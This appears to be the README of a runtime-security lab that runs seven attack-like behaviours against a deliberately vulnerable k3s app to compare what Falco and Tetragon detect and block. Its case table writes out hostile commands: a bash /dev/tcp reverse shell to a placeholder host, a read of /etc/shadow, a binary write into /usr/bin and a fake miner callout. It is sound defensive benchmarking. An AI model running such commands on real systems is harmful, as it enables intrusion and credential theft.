# runtime-security-lab

A deliberately vulnerable web app on a one-node k3s cluster, seven attack-like behaviours run against it, and the same run under Falco and Tetragon. It records what each tool caught, how long the alert took to reach the node's disk, what each costs under steady load, and what Tetragon can block (and what still gets through when it does).

Write-up: [Falco vs Tetragon: what your containers do at runtime, measured](https://devops-daily.com/posts/falco-vs-tetragon-runtime-security-measured)

## Run it

You need a throwaway Ubuntu 24.04 amd64 host and a root shell. We used a 4 vCPU / 8 GB CPU-Optimized DigitalOcean droplet. Do not run it anywhere you care about: the victim app executes shell commands on request, and the run installs and removes kernel-level agents many times.

```bash
git clone https://github.com/The-DevOps-Daily/runtime-security-lab && cd runtime-security-lab
scripts/00-bootstrap.sh                     # as root: k3s, helm, fortio, builds the victim image
scripts/60-run-all.sh 2>&1 | tee run.log    # detection, enforcement, overhead (~1.5 h)
python3 analysis/summarize.py results       # writes results/summary/
```

The BPF LSM enforcement set needs `bpf` in the kernel's active LSM list, which Ubuntu 24.04 does not enable by default:

```bash
cat /sys/kernel/security/lsm        # lockdown,capability,landlock,yama,apparmor on our droplet
scripts/70-enable-bpf-lsm.sh        # adds lsm=...,bpf to the kernel command line and reboots
scripts/20-tool.sh install tetragon && SET=lsm scripts/50-enforce.sh 5
```

## What runs

```text
fortio (host) ──> web (nginx, 1 CPU)          overhead load
curl (host)   ──> victim:8080/run?case=X       the "command injection"
victim ──> NODE_IP:4444 / :3333                attacker listener on the host (scripts/listener.py)
```

`victim/app.py` runs a fixed shell command per case, the way a command-injection bug would, and records the wall clock right before it starts it. The cases:

| case | what it does |
| --- | --- |
| `shell` | the web process (python) spawns `sh -c id` |
| `shadow` | `cat /etc/shadow` |
| `binwrite` | `echo pwned > /usr/bin/rtsec-evil` |
| `outbound` | `curl http://1.1.1.1/` |
| `revshell` | `bash -i >& /dev/tcp/NODE_IP/4444 0>&1`; the listener sends one command and records the reply |
| `miner` | copies a binary to `/tmp/xmrig` and runs it with `-o stratum+tcp://NODE_IP:3333`; `victim/fake-miner.c` sends a Stratum login line and burns one CPU for 3 s. It mines nothing. |
| `kexec` | `kubectl exec -it victim -- sh` with a real TTY (via `script`) |

NODE_IP is the droplet's public address, so the connections go to a non-cluster address the tools treat as outbound. The packets never leave the host; the listener tells us exactly what arrived.

## Configurations

| config | what is installed |
| --- | --- |
| `none` | nothing |
| `falco` | Falco 0.45.2 (chart 9.2.2), modern eBPF driver, default stable ruleset |
| `falco-all` | the same plus Falco's incubating and sandbox rulesets |
| `tetragon-bare` | Tetragon 1.8.0 (chart 1.8.0), no TracingPolicy: process exec/exit events only |
| `tetragon` | the same plus the two policies in `k8s/tetragon/detect/` |

Everything else is chart defaults. Versions are pinned in `scripts/versions.env`.

Tetragon has no ruleset. A case counts as detected by Tetragon when an event matches the predicate for that case in `analysis/summarize.py` (`TETRAGON_PREDICATES`): a hit on one of our two policies, or a `process_exec` a one-line filter would flag. Falco counts when any of its rules fires for the victim pod in the case window.

## Scripts

| script | does |
| --- | --- |
| `00-bootstrap.sh` | k3s, helm, fortio, victim image |
| `10-workloads.sh` | `lab` namespace: victim, web (nginx), bench |
| `20-tool.sh` | install/uninstall one configuration |
| `30-detect.sh` | each case 10 times; records the app's view, the listener's view and every alert with the time it hit the disk (`stamp-tail.py`) |
| `40-overhead.sh` | idle 60 s, fortio 2,000 req/s for 60 s, fortio unlimited for 30 s, 5,000 execs, 2,000,000 one-byte dd reads and writes; agent CPU and memory per phase (`procsnap.py`) |
| `50-enforce.sh` | applies each policy in `k8s/tetragon/enforce/` (or `enforce-lsm/`) and records what still got through |
| `60-run-all.sh` | all of it, overhead in 3 rounds with the order rotated |
| `analysis/summarize.py` | `results/` to `results/summary/`; refuses interrupted or mixed-code runs |

## Results

See `results/summary/summary.md` (generated) and the post. Raw files are in `results/`.
